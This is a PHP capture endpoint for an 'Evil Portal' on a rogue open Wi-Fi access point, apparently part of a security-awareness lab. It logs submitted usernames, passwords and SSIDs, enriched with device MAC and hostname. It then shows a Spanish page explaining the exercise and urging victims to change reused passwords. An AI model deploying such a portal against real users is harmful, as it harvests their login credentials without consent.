<?php
/**
 * RF5 WolfLab - Evil Portal capture endpoint (module-independent).
 * Logs the submitted credentials enriched with MAC + hostname (dnsmasq leases)
 * and shows the educational page. Works whether or not the Evil Portal module's
 * PHP base class is present. For internet pass-through, route through
 * WolfLab.php / the module instead (see README).
 */
$__wolf_lib = null;
foreach (array('/root/wolflab/lib/sheep.php', __DIR__ . '/../../lib/sheep.php', __DIR__ . '/lib/sheep.php') as $__p) {
    if (is_file($__p)) { $__wolf_lib = $__p; break; }
}
if ($__wolf_lib) { require $__wolf_lib; }

$alias = 'Oveja';
if (function_exists('wolf_capture') && $_SERVER['REQUEST_METHOD'] === 'POST') {
    $rec = wolf_capture(array(
        'username' => isset($_POST['username']) ? $_POST['username'] : '',
        'password' => isset($_POST['password']) ? $_POST['password'] : '',
        'ssid'     => isset($_POST['ssid']) ? $_POST['ssid'] : '',
        'source'   => 'portal',
    ));
    $alias = 'Oveja ' . str_pad((string)$rec['seq'], 3, '0', STR_PAD_LEFT);
}
header('Content-Type: text/html; charset=utf-8');
header('Cache-Control: no-store');
?><!doctype html><html lang="es"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Ejercicio de seguridad</title>
<style>
body{background:#0d1424;color:#e9eef8;font:18px system-ui;line-height:1.7;padding:8vw;max-width:800px;margin:auto}
h1{color:#83e4ba}strong{color:#ffc780}
</style></head><body>
<h1>🐺 Era un ejercicio de seguridad</h1>
<p>Tu referencia: <strong><?php echo htmlspecialchars($alias, ENT_QUOTES, 'UTF-8'); ?></strong></p>
<p>Acabás de enviar tu <strong>usuario y contraseña en texto plano</strong> por HTTP, a través de una red Wi-Fi abierta que no controlás. Ese dato ya apareció en el mural del ejercicio en segundos.</p>
<p>Con <strong>HTTPS/TLS</strong>, nadie en la red —ni quien opera el punto de acceso— puede leer lo que escribís. Sin cifrado, cualquiera en el medio lo ve.</p>
<p>El nombre de una red no demuestra quién la administra. Verificá el SSID y el portal por los canales oficiales antes de entregar credenciales.</p>
<p><strong>Si la contraseña que ingresaste es real o la reutilizás en otros servicios, cambiala.</strong> Desconectá y olvidá esta red.</p>
</body></html>
